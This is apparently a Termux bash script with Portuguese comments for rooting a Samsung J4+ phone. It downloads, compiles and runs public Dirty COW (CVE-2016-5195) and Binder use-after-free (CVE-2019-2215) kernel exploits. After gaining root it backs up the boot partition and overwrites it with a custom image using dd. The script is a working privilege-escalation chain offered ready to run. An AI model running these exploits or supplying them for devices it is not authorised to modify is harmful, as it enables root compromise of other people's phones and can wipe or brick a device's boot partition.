#!/data/data/com.termux/files/usr/bin/bash
# Termux Exploid — versão final usando exploid.img diretamente
# Samsung J4+ msm8917 armeabi-v7a

set -e

# --- Cores ANSI ---
RED="\033[1;31m"
GREEN="\033[1;32m"
YELLOW="\033[1;33m"
BLUE="\033[1;34m"
CYAN="\033[1;36m"
NC="\033[0m"

WORKDIR=~/Termux-Exploid
BOOTSDCARD=$WORKDIR/exploid.img
BACKUPDIR=/sdcard/boot-backups
LOGDIR=$WORKDIR/logs
LOGFILE=$LOGDIR/exploit.log
REPORTFILE=$WORKDIR/exploit-report.txt

mkdir -p "$WORKDIR" "$BACKUPDIR" "$LOGDIR"
chmod 700 "$WORKDIR" "$BACKUPDIR" "$LOGDIR"

# --- Verifica se o exploid.img existe ---
if [ ! -f "$BOOTSDCARD" ]; then
    echo -e "${RED}[-] Arquivo exploid.img não encontrado em $WORKDIR${NC}"
    exit 1
fi
chmod 700 "$BOOTSDCARD"
echo -e "${GREEN}[+] exploid.img pronto para flash${NC}\a"

# --- Instalar pacotes necessários ---
pkg update -y && pkg upgrade -y
pkg install -y git clang make gzip tmux pv

# --- Clonar e compilar exploits ---
git clone https://github.com/timwr/CVE-2016-5195.git dirtycow || true
cd dirtycow
clang dirtycow.c -o dirtycow
chmod 700 dirtycow
cd ..

git clone https://github.com/timwr/CVE-2019-2215.git binder2215 || true
cd binder2215
clang exploit.c -o binder2215
chmod 700 binder2215
cd ..

# --- Barra de progresso ---
progress_bar() {
    local DURATION=$1
    local MSG=$2
    local INTERVAL=0.1
    local STEPS=$(echo "$DURATION / $INTERVAL" | bc)
    echo -en "${YELLOW}$MSG [${NC}"
    for ((i=0;i<STEPS;i++)); do
        echo -en "${BLUE}#${NC}"
        sleep $INTERVAL
    done
    echo -e "${YELLOW}] done${NC}\a"
}

# --- Script principal ---
main_script() {
    echo "Data: $(date)" > $REPORTFILE

    echo -e "${CYAN}[*] Executando Dirty COW...${NC}"
    dirtycow/dirtycow | tee -a $LOGDIR/dirtycow.log &
    progress_bar 10 "Dirty COW"
    wait

    echo -e "${CYAN}[*] Executando Binder UAF...${NC}"
    binder2215/binder2215 | tee -a $LOGDIR/binder2215.log &
    progress_bar 10 "Binder UAF"
    wait

    # --- Testa root ---
    ROOT_OK=0
    if command -v su >/dev/null 2>&1; then
        WHOAMI=$(su -c whoami 2>/dev/null || true)
        if [ "$WHOAMI" = "root" ]; then
            ROOT_OK=1
            echo -e "${GREEN}[+] Root detectado!${NC}\a"
            echo "Root detectado: sim" >> $REPORTFILE
        else
            echo -e "${RED}[-] Root não detectado${NC}\a"
            echo "Root detectado: não" >> $REPORTFILE
        fi
    else
        echo -e "${RED}[-] Root não detectado${NC}\a"
        echo "Root detectado: não" >> $REPORTFILE
    fi

    if [ $ROOT_OK -eq 1 ]; then
        TIMESTAMP=$(date +%Y%m%d%H%M%S)
        BACKUPBOOTSDCARD="$BACKUPDIR/boot-backup-$TIMESTAMP.img"
        BACKUPBOOTGZ="$BACKUPDIR/boot-backup-$TIMESTAMP.img.gz"

        echo -e "${CYAN}[*] Criando backup do boot original...${NC}"
        su -c "dd if=/dev/block/platform/soc/7824900.sdhci/by-name/boot of=$BACKUPBOOTSDCARD bs=1M | pv -p -t -e > /dev/null"
        su -c "gzip -c $BACKUPBOOTSDCARD > $BACKUPBOOTGZ"
        echo -e "${GREEN}[+] Backup completo: $BACKUPBOOTSDCARD e $BACKUPBOOTGZ${NC}\a"

        echo -e "${CYAN}[*] Gravando exploid.img...${NC}"
        su -c "pv -p -t -e $BOOTSDCARD | dd of=/dev/block/platform/soc/7824900.sdhci/by-name/boot bs=1M"

        FLASH_OK=$(su -c "cmp $BOOTSDCARD /dev/block/platform/soc/7824900.sdhci/by-name/boot >/dev/null 2>&1 && echo ok || echo fail")
        if [ "$FLASH_OK" != "ok" ]; then
            echo -e "${RED}[!] Flash falhou! Restaurando backup...${NC}\a"
            su -c "pv -p -t -e $BACKUPBOOTSDCARD | dd of=/dev/block/platform/soc/7824900.sdhci/by-name/boot bs=1M"
            echo -e "${GREEN}[+] Boot restaurado automaticamente!${NC}\a"
        else
            echo -e "${GREEN}[+] exploid.img gravado com sucesso!${NC}\a"
        fi
    else
        echo -e "${RED}[!] Nenhum exploit conseguiu root${NC}\a"
    fi

    echo -e "${CYAN}[*] Script finalizado! Logs e relatório em $WORKDIR${NC}\a"
    echo "Logs detalhados: $LOGDIR/"
    echo "Relatório resumido: $REPORTFILE"
}

# --- Configuração TMUX ---
tmux kill-session -t exploit_pro 2>/dev/null || true
tmux new-session -d -s exploit_pro
tmux send-keys -t exploit_pro "bash $0 main" C-m
tmux new-window -t exploit_pro:2 -n dirtycow "tail -f $LOGDIR/dirtycow.log"
tmux new-window -t exploit_pro:3 -n binder2215 "tail -f $LOGDIR/binder2215.log"
tmux new-window -t exploit_pro:4 -n geral "tail -f $LOGFILE"
tmux attach -t exploit_pro

# --- Executa script principal se chamado com "main" ---
if [ "$1" = "main" ]; then
    main_script
fi
